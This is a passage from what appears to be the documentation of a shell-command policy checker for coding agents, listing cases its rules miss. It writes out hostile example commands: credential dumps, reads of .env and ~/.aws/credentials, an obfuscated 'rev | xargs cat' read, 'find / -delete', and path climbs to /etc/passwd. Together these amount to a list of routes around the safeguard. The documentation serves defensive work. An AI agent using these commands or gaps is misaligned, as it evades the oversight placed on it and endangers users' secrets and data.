  `.valgrindrc` or a firejail profile in `~/.config/firejail` among them (firejail's
  `--profile=:NAME` is looked up there too); a `$` word of
  `ssh`; and, as 1.2.0 says, a deny rule against a program word the shell makes
  (`{rm,-rf} /tmp/x`, zsh's `=rm`).
- A relative target is read as written and under each directory the line changes to, and
  held under one it cannot follow (`cd "$D"`), but not under the shell's own: a climb of
  one or two levels (`> ../../etc/passwd` from `/app`) is judged as written, and a
  link the line did not make is not followed (`> link-to-a-device`, a link an earlier
  call made). `redirect_allow` is case-sensitive. The system paths are Linux's;
  macOS's `/private/etc`, `/private/var` and `/private/tmp` are read as `/etc`, `/var` and
  `/tmp`.
- With `default="allow"`, a command no rule names is allowed: `find / -delete` included.
  Add `find -delete` to `deny` in a deny-list policy.
- What a program reads without naming it: `gh auth token`, `aws configure
  export-credentials`, `kubectl config view --raw`, `printenv`, `env`, or a pager a
  repository's config names. Deny those programs if they matter.
- A path that reaches the command another way than its words: a file list (`tar -T list`,
  `xargs -a` is read but what the list holds is not), a relative path after the working
  directory changed in an earlier call (a coding agent's shell keeps its `cd`), a
  symbolic link to a denied file, or a recursive read of a directory that is not denied
  but holds one (`grep -r KEY .` reads a project's `.env`; `rg` skips hidden files unless
  told; `find . -exec cat {} +` reads every file below `.`). A file an awk program names in
  its own text (`awk '{getline < "f"}'`) is not read; sed's `r` is refused as before. A
  file reader `xargs` or `parallel` runs on paths the line does not spell out (`ls |
  xargs cat`, `echo vne. | rev | xargs cat`, `xargs cat < list`) is asked about or denied,
  as is an `xargs -I` or `find -exec` replace string inside a longer word (`xargs -I% cat
  /proc/self/%`); a plain `{}` reads what `find` finds below its start directories, which
  are read. An unquoted glob after `find -name` (`find . -name *.go`) is expanded by the
  shell before `find` sees it: the policy reads it as a glob, so `-name *.env` in a `find`
  that hands paths on is refused and `-name *.go` is not.
- `*.pem` and `*.key` are not in `read_deny`: certificates share the suffix, and `openssl
  req -key k.pem` or `openssl x509 -in c.pem` print no key. A key under `~/.ssh` is still
  refused; add `*.pem` to `read_deny` if your keys live elsewhere.
- The `-i` key of ssh and its siblings, and `ssh-keygen` and `ssh-add`, are trusted not to
  print a private key. A remote command's paths (`ssh host cat ~/.aws/credentials`) are
  read as local ones, so they are refused too.
- A host name that resolves to an internal address (`127.0.0.1.nip.io`, an internal DNS
  name) passes the URL check; so does a host an `ssh`, `scp` or `git@host:` target names,
  which are not URLs and not network clients here, and a host a database client, a port
  scanner or a container registry names without a scheme (`psql -h 10.0.0.5`, `redis-cli
  -h`, `nmap 10.0.0.5`, `docker pull 10.0.0.5:5000/img`): those connect to internal
  addresses as routine work. Deny the programs if they matter. curl's own configuration
  file in its default place (`~/.curlrc`) is not read.
- What the environment sets before the line runs: a `GLOBIGNORE` or `dotglob` already on,
  a `CDPATH` or `RIPGREP_CONFIG_PATH` exported earlier, a variable the line reads but does
  not set in a program that is not a file reader (matched as written). A coding agent's
  shell may keep them between calls.
- `tree -o FILE` (`--output`, attached, in a cluster) is read as a write and judged as a `>`
  target (peggco/pegg#210); `tree -R`, which writes `00Tree.html` into each directory, is
  not read.
